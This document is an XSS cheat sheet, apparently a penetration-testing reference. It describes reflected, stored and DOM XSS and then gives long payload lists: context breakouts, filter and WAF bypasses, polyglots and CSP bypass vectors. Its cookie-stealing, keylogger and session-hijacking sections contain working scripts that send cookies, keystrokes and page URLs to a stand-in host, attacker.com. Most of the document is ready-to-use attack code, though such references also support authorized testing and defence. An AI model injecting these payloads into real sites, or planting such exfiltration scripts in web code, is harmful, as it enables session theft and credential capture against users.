# Cross-Site Scripting (XSS)

## Overview

XSS occurs when user-controlled input is reflected or stored in a web page without proper sanitization, allowing execution of arbitrary JavaScript in the victim's browser context.

## Types of XSS

### Reflected XSS

Input is immediately reflected in the response without storage.

```
# Basic reflected
https://target.com/search?q=<script>alert(1)</script>
https://target.com/page?name=<img src=x onerror=alert(1)>

# In URL fragment (check client-side handling)
https://target.com/page#<script>alert(1)</script>
```

### Stored XSS

Payload is persisted (database, file, log) and rendered to other users.

Common injection points:
- User profiles (display name, bio, avatar URL)
- Comments / forum posts
- File names (uploaded files)
- Email headers (webmail applications)
- Error logs viewed in admin panels

### DOM XSS

Payload never reaches the server; vulnerable client-side JavaScript processes attacker-controlled input.

**Common Sources (attacker-controlled):**
- `document.location` / `location.hash` / `location.search`
- `document.referrer`
- `document.cookie`
- `window.name`
- `postMessage` data
- Web storage (`localStorage`, `sessionStorage`)

**Common Sinks (dangerous functions):**
- `innerHTML` / `outerHTML`
- `document.write()` / `document.writeln()`
- `eval()` / `setTimeout()` / `setInterval()` / `Function()`
- `element.setAttribute()` with event handlers
- `jQuery.html()` / `$()` / `.append()` / `.after()`
- `element.src` / `element.href`

**DOM XSS Example:**
```javascript
// Vulnerable code
var search = document.location.hash.substring(1);
document.getElementById("results").innerHTML = "You searched for: " + search;

// Exploit
https://target.com/page#<img src=x onerror=alert(document.cookie)>
```

## Common Payloads

### Basic Payloads

```html
<script>alert(1)</script>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

### Cookie Stealing

```html
<script>new Image().src="https://attacker.com/steal?c="+document.cookie</script>
<script>fetch('https://attacker.com/steal?c='+document.cookie)</script>
<img src=x onerror="this.src='https://attacker.com/?c='+document.cookie">
```

### Keylogger

```html
<script>
document.onkeypress=function(e){
  new Image().src="https://attacker.com/log?k="+e.key;
}
</script>
```

### Session Hijacking via Fetch

```html
<script>
fetch('https://attacker.com/steal', {
  method: 'POST',
  body: JSON.stringify({cookies: document.cookie, url: location.href}),
  mode: 'no-cors'
});
</script>
```

## Context-Aware Injection

### HTML Context

```html
<!-- Standard tag injection -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
```

### Attribute Context

```html
<!-- Breaking out of attribute -->
" onmouseover="alert(1)
" onfocus="alert(1)" autofocus="
' onmouseover='alert(1)

<!-- Event handler without quotes -->
" onmouseover=alert(1) x="

<!-- Breaking out of tag entirely -->
"><script>alert(1)</script>
'><script>alert(1)</script>
```

### JavaScript Context

```javascript
// Breaking out of JS string
';alert(1)//
";alert(1)//
\';alert(1)//

// Template literals
${alert(1)}
`${alert(1)}`

// Breaking out of JS block
</script><script>alert(1)</script>
```

### URL/href Context

```html
javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```

### CSS Context

```css
/* Expression (IE only, legacy) */
xss: expression(alert(1));

/* url() based */
background: url(javascript:alert(1));
```

## Filter Bypass Techniques

### Case Variation

```html
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x ONERROR=alert(1)>
<iMg SrC=x OnErRoR=alert(1)>
```

### Encoding Bypasses

```html
<!-- HTML entity encoding -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
<img src=x onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>

<!-- Double URL encoding -->
%253Cscript%253Ealert(1)%253C%252Fscript%253E

<!-- Unicode encoding -->
<script>\u0061\u006c\u0065\u0072\u0074(1)</script>

<!-- Mixed encoding -->
<img src=x onerror="&#x61;lert(1)">
```

### Tag and Event Handler Alternatives

```html
<!-- Less common tags -->
<details open ontoggle=alert(1)>
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
<math><mtext><table><mglyph><svg onload=alert(1)>
<isindex action="javascript:alert(1)" type=image>

<!-- SVG-based -->
<svg><script>alert(1)</script></svg>
<svg/onload=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x>
```

### Bypassing `<script>` Filters

```html
<!-- Split tag -->
<scr<script>ipt>alert(1)</script>

<!-- Null byte (legacy) -->
<scri%00pt>alert(1)</script>

<!-- Alternative execution without <script> -->
<img src=x onerror=alert(1)>
<body/onload=alert(1)>
<input/onfocus=alert(1) autofocus>
```

### Bypassing Parentheses Filters

```html
<script>alert`1`</script>
<script>onerror=alert;throw 1</script>
<script>{onerror=alert}throw 1</script>
<script>alert?.('XSS')</script>
<img src=x onerror="window['alert'](1)">
```

### Bypassing Quote Filters

```html
<script>alert(/XSS/.source)</script>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src=x onerror=alert(1)>
```

## WAF Evasion

### Chunked / Multipart Encoding

Use `Transfer-Encoding: chunked` to split payloads across chunks.

### Polyglot Payloads

```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*&lt;svg/*/onload=alert()//>
```

### Using Less Common Protocols

```html
<a href="javascript:alert(1)">click</a>
<iframe src="javascript:alert(1)">
<form action="javascript:alert(1)"><input type=submit>
```

## Detection Tips

- Inject canary strings (e.g., `abc123<>"'`) and observe what gets reflected/encoded
- Check all reflection points: HTML body, attributes, JavaScript blocks, URL parameters
- Test each context separately with context-appropriate payloads
- Look for DOM sources/sinks in client-side JavaScript
- Check response headers: `Content-Type`, `X-XSS-Protection`, `Content-Security-Policy`

## CSP Bypass Vectors

```html
<!-- If unsafe-inline is allowed -->
<script>alert(1)</script>

<!-- If a CDN is whitelisted -->
<script src="https://allowed-cdn.com/angular.js"></script>
<div ng-app ng-csp><div ng-click="$event.view.alert(1)">click</div>

<!-- JSONP endpoint on whitelisted domain -->
<script src="https://allowed.com/jsonp?callback=alert(1)//"></script>

<!-- Base tag injection (if base-uri not restricted) -->
<base href="https://attacker.com/">
```

## Tools

- **Burp Suite**: Active scanner, Intruder with XSS payload lists
- **XSStrike**: Advanced XSS detection with fuzzing and context analysis
- **Dalfox**: Parameter analysis and XSS scanning
- **kxss**: Fast reflected XSS scanner
- **DOM Invader** (Burp): Automated DOM XSS testing
